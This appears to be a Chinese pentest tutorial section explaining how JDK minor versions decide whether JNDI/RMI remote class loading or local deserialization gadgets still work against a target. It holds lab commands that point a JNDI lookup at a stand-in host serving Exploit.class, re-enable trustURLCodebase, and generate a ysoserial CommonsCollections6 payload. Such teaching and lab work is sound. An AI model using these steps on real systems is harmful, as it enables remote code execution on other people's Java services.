JDK
========================================

本节导学
----------------------------------------
学完这一节，你能把"目标 JDK 到底是哪个小版本"变成一句可验证的结论，并据此判断 JNDI、RMI、反序列化三条路里哪条还通。这一节不教新漏洞，只教你认清版本闸门——Java 侧的绝大多数失败都卡在这里。
前置知识：JNDI 与 RMI 的机制（见 ``language/java/jndi`` 与 ``language/java/rmi``）、JVM 启动参数（见 ``language/java/opt``）。
工作中它出现在：复现失败后的第一轮排查、写报告时界定影响范围、给甲方解释"为什么升级到 8u191 之后打不动了"。

原理
----------------------------------------
可以把 JDK 小版本理解成一排保险丝。每个危险能力（远程加载类、任意反序列化）出厂时都接着一根保险丝，Oracle 按 CVE 节奏一根一根掐掉：先默认关掉信任开关，再加白名单，最后删掉整条反射入口。
因果链：早期版本允许客户端按服务端给的地址去下载并实例化类 → 攻击者只要能让目标连上自己的目录服务就能执行代码 → 官方把"是否信任远程 codebase"的默认值改成 false → 这条路必须换成"返回本地已有 gadget"的走法。

三个关键开关
----------------------------------------
- ``com.sun.jndi.rmi.object.trustURLCodebase``：RMI 返回 Reference 时是否加载远程工厂类
- ``com.sun.jndi.ldap.object.trustURLCodebase``：LDAP 返回 Reference 时是否加载远程工厂类
- ``com.sun.jndi.cosnaming.object.trustURLCodebase``：CORBA 命名服务的同类开关
- ``java.rmi.server.useCodebaseOnly``：RMI 是否允许自动加载远程类文件，与上面三项互补

除这三个开关，还有两处结构性变化：JEP 290 引入的进程级序列化过滤器（可在 ``java.security`` 里配 ``jdk.serialFilter``），以及若干"默认关闭"的反射入口被直接删除。

版本变化清单
----------------------------------------
JDK 8：

- 8u251：``com.sun.org.apache.bcel.internal.util.ClassLoader`` 类被删除，BCEL 那条经典 ClassLoader 链失效
- 8u191：LDAP 远程 Reference 代码默认不信任，``com.sun.jndi.ldap.object.trustURLCodebase`` 默认 false
- 8u121：RMI 加入反序列化白名单机制；RMI 远程 Reference 代码默认不信任，影响 RMI + Reference 的攻击方式
- 8u113：``com.sun.jndi.rmi.object.trustURLCodebase`` 与 ``com.sun.jndi.cosnaming.object.trustURLCodebase`` 默认为 false
- JDK 8 早期：``sun.net.www.protocol`` 不再支持 gopher 协议，gopher 打 Redis 的用法失效

JDK 7：

- 7u201：LDAP 远程 Reference 代码默认不信任
- 7u122：``com.sun.jndi.rmi.object.trustURLCodebase`` 与 ``com.sun.jndi.cosnaming.object.trustURLCodebase`` 默认为 false
- 7u40：``java.io.File`` 增加 ``isInvalid`` 方法，检测文件名中的空字节，截断类绕过被堵

JDK 6：

- 6u211：LDAP 远程 Reference 代码默认不信任
- 6u141：``com.sun.jndi.rmi.object.trustURLCodebase`` 与 ``com.sun.jndi.cosnaming.object.trustURLCodebase`` 默认为 false
- 6u45：``java.rmi.server.useCodebaseOnly`` 默认为 true，禁用自动加载远程类文件

分类与判断
----------------------------------------
按版本线分，判据是能否远程加载。
- 8u101 及更早：RMI 与 LDAP 都允许远程加载，最省事
- 8u113 到 8u190：RMI 被关，LDAP 仍可，主战场转向 LDAP
- 8u191 及之后：两条远程加载都关，只能走本地 gadget
- JDK 11 / 17 / 21：连本地工厂类也被限制，靠目标 classpath 的依赖找链

按获取方式分，判据是你能拿到多少信息。
- 报错页或响应头带版本串：最直接，注意可能是伪造或容器改写
- T3 的 ``HELO`` 回包带版本：WebLogic 场景常用
- 序列化报错堆栈里的类名与行号：能反推小版本区间
- 只能拿到大版本：按最坏情况假设，先试本地 gadget

前置知识速查
----------------------------------------
- 看版本：``java -version``，输出里 ``1.8.0_191`` 的 ``191`` 才是小版本
- 看开关：``jcmd PID VM.flags`` 或 ``jinfo -flags PID``
- 看策略：``-Djava.security.properties=...`` 指定的覆盖文件优先级高于默认
- 序列化过滤器：``-Djdk.serialFilter='!com.example.*;maxdepth=5'`` 或 ``java.security`` 里配置
- 判断顺序：先大版本，再小版本，最后看有没有额外启动参数

环境准备
----------------------------------------
- 三个 JDK 并列安装：8u102、8u191、17，各自独立目录，用绝对路径调用
- 一个最小的 lookup 客户端，用来验证远程加载是否还通
- 一个引用服务（本地 marshalsec 或自写的 LDAP 服务），端口用 PORT 占位
- 抓包与日志：确认客户端有没有真的去取 ``.class``

第一步：先确定版本区间
----------------------------------------
::

    java -version
    # 输出示例：java version "1.8.0_191"

    # 目标侧没有 shell 时，从这些地方反推
    curl -sI http://TARGET:PORT/ | grep -i -E 'server|x-powered-by'
    curl -s "http://TARGET:PORT/不存在路径" | grep -oE 'Apache Tomcat/[0-9.]+'

应看到：能拿到 ``1.8.0_191`` 这样的串就直接落区间；只有大版本时，记下"8 系列"，后续按最坏情况假设。

第二步：验证远程加载还通不通
----------------------------------------
::

    # 客户端只做 lookup，不加任何参数
    java -cp . LookupDemo JNDI_URL

    # 同时看引用服务的日志与 HTTP 侧有没有 class 请求
    tail -f refserver.log

其中 JNDI_URL 形如 ``ldap://app.example.com:PORT/Exploit``，域名统一用 example.com。
应看到：8u102 上 HTTP 日志出现 ``GET /Exploit.class``，客户端打印静态块内容；8u191 上只有目录服务连接、没有 class 请求。判据是"有没有取 class"，不是"有没有报错"。

第三步：手动把保险丝接回去，确认结论
----------------------------------------
::

    java -Dcom.sun.jndi.ldap.object.trustURLCodebase=true \
         -cp . LookupDemo JNDI_URL

应看到：高版本上加上开关后又能取到 class。这一步证明"不是链路写错，而是默认值挡住了"，报告里可以据此写清前置条件。

第四步：按版本选路径
----------------------------------------
::

    # 8u191 之后：不依赖远程加载，改发本地 gadget
    java -jar ysoserial.jar CommonsCollections6 "id" > payload.bin

    # 目标侧确认依赖是否存在（有源码或能读目录时）
    find / -name "commons-collections*.jar" 2>/dev/null

应看到：payload 生成成功只是第一步，真正判读要看目标有没有对应 jar。没有依赖时，换 chain 或改走框架自身的入口。

验证与判读
----------------------------------------
- 成功：目标取回 class 并执行，或本地 gadget 在目标进程里触发了可观察行为
- 只连不取：远程加载已被关闭，属预期，改走本地 gadget
- 取回但不执行：类名、包名与引用里声明的不一致，或工厂构造抛异常
- 失败时先查三件事：小版本、启动参数里是否显式打开了信任开关、目标能否出网

常见坑
----------------------------------------
- 现象：本地 8u102 成功，目标失败。原因：目标小版本更晚，远程加载已关。
- 现象：``java -version`` 与进程实际版本不一致。原因：容器里 PATH 指向另一个 JDK，用 ``/proc/PID/exe`` 或 ``jcmd`` 复核。
- 现象：加了 ``-D`` 参数无效。原因：``java.security`` 里的同名属性优先级更高，或被启动脚本覆盖。
- 现象：以为 8u191 就绝对安全。原因：只关了远程加载，本地 gadget 与框架入口仍在。
- 现象：报错堆栈里类名带版本线索却被忽略。原因：没把堆栈当作指纹来源，实际上它比响应头可靠。

练习
----------------------------------------
1. 在 8u102、8u191、17 上各跑一次同样的 lookup，把三段结果写成对照表
2. 用 ``jcmd`` 读出一个运行中进程的全部 ``-D`` 参数，找出与信任边界相关的项
3. 给一个只有大版本号的目标，写出你的判定流程与每一步的验证动作
4. 用 ``-Djdk.serialFilter`` 让一次合法反序列化失败，说明过滤器与信任开关的区别
5. 组合题：目标是 8u191 且不出网，设计一条只用本地类完成验证的方案，并写清前置条件

小结
----------------------------------------
原理：官方用"默认关信任 + 白名单 + 删入口"三步逐步收紧，小版本决定哪条路还通。
判据：先定小版本，再看启动参数有没有把开关接回去，最后看目标 classpath。
动作：远程加载不通就换本地 gadget，报告里写清"版本 + 开关 + 依赖"三要素。

参考链接
----------------------------------------
- `JDK 8 Release Notes <https://www.oracle.com/java/technologies/javase/8u-relnotes.html>`_
- `JDK 7 Release Notes <https://www.oracle.com/java/technologies/javase/7u-relnotes.html>`_
- `JEP 290: Filter Incoming Serialization Data <https://openjdk.org/jeps/290>`_
- `Java Serialization Filtering <https://docs.oracle.com/en/java/javase/17/core/serialization-filtering1.html>`_
